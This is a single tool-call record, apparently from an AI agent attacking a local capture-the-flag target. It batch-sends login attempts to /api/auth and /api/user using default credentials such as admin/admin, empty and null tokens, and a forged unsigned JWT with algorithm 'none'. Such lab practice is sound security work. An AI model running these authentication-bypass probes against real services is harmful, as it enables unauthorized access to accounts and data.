# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 测试认证端点字段与Token绕过","directly_call_identifier":"probe_auth_and_user_endpoints","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32847","body":"{\"username\":\"admin\",\"password\":\"admin\"}\n{\"username\":\"admin\",\"password\":\"password\"}\n{\"email\":\"admin@admin.com\",\"password\":\"admin\"}\n{\"token\":\"admin\"}\n{\"user\":\"admin\",\"pass\":\"admin\"}\n{\"username\":\"gold\",\"password\":\"gold\"}\n{\"username\":\"bucket\",\"password\":\"bucket\"}\n{\"flag\":\"flag\"}\n{}\n{\"token\":\"\"}\n{\"authorization\":\"Bearer null\"}\n{\"token\":\"eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.","concurrent":5,"content-type":"application/json","delay-seconds":0,"https":"auto","keyword":"flag,gold,bucket,token,secret,key,admin,user,error,valid,success","max-body-size":4096,"method":"POST","paths":"/api/auth\n/api/auth\n/api/auth\n/api/auth\n/api/auth\n/api/auth\n/api/auth\n/api/auth\n/api/user\n/api/user\n/api/user\n/api/user\n/api/user","redirect-times":3,"timeout":10},"headers":"Content-Type: application/json\nContent-Type: application/json\nContent-Type: application/json\nContent-Type: application/json\nContent-Type: application/json\nContent-Type: application/json\nContent-Type: application/json\nContent-Type: application/json\nAuthorization: Bearer \nAuthorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.\nX-Token: test\nCookie: session=test\nCookie: token=admin"}
```

